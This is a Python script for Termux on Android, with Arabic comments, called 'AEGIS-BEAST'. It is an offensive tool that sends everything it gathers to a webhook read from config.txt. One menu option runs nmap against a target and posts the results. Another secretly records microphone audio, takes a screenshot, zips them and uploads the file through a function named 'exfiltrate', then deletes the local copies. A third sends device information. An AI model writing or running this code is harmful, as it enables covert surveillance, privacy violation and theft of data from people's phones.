import os, time, subprocess, requests, shutil

# --- نظام قراءة الإعدادات السري ---
def load_webhook():
    try:
        if not os.path.exists("config.txt"):
            print(f"\033[91m[!] خطأ: ملف config.txt غير موجود!\033[0m")
            exit()
        with open("config.txt", "r") as f:
            content = f.read().strip()
            # نقوم بالبحث عن الجزء الذي يلي علامة اليساوي
            return content.split("=")[1].strip()
    except Exception as e:
        print(f"\033[91m[!] خطأ في قراءة ملف الإعدادات: {e}\033[0m")
        exit()

WEBHOOK_URL = load_webhook()
RED, GREEN, CYAN, RESET = '\033[91m', '\033[92m', '\033[96m', '\033[0m'

# --- بقية وظائف الوحش ---
def run_cmd(cmd):
    try:
        return subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT).decode()
    except:
        return "Command Not Available"

def exfiltrate(folder_name, title):
    if os.path.exists(folder_name) and os.listdir(folder_name):
        shutil.make_archive(folder_name, 'zip', folder_name)
        with open(f"{folder_name}.zip", 'rb') as f:
            requests.post(WEBHOOK_URL, files={'file': f}, data={"content": f"**[Aegis-Report]**: {title}"})
        os.remove(f"{folder_name}.zip")
        shutil.rmtree(folder_name)
        print(f"{GREEN}[+] تم إرسال {title} بنجاح.{RESET}")
    else:
        print(f"{RED}[!] لا توجد بيانات للرفع.{RESET}")

def task_recon():
    target = input(f"{CYAN}>> أدخل الهدف (IP/Domain): {RESET}")
    print(f"{CYAN}[*] جاري الفحص...{RESET}")
    out = run_cmd(f"nmap -F {target}")
    requests.post(WEBHOOK_URL, json={"content": f"**[Network Recon]**:\n```\n{out}\n```"})
    print(f"{GREEN}[+] تم إرسال تقرير الشبكة.{RESET}")

def task_media():
    if os.path.exists("media_cap"): shutil.rmtree("media_cap")
    os.makedirs("media_cap")
    print(f"{RED}[*] جارٍ التقاط الميديا...{RESET}")
    os.system("termux-microphone-record -l 3 -f media_cap/audio.wav > /dev/null 2>&1")
    os.system("termux-screenshot media_cap/snap.png > /dev/null 2>&1")
    time.sleep(4)
    exfiltrate("media_cap", "Media_Package")

def task_sys_intel():
    if os.path.exists("sys_info"): shutil.rmtree("sys_info")
    os.makedirs("sys_info")
    print(f"{CYAN}[*] جمع بيانات النظام...{RESET}")
    batt = run_cmd("termux-battery-status")
    with open("sys_info/battery.txt", "w") as f: f.write(batt)
    exfiltrate("sys_info", "System_Intelligence")

def main():
    os.system('clear')
    print(f"{CYAN}=== AEGIS-BEAST [SECURE VERSION] ==={RESET}")
    while True:
        print(f"\n{CYAN}1{RESET}. فحص الشبكة | {CYAN}2{RESET}. ميديا | {CYAN}3{RESET}. نظام | {CYAN}4{RESET}. خروج")
        choice = input(f"{GREEN}AEGIS >> {RESET}")
        if choice == '1': task_recon()
        elif choice == '2': task_media()
        elif choice == '3': task_sys_intel()
        elif choice == '4': break

if __name__ == "__main__":
    main()
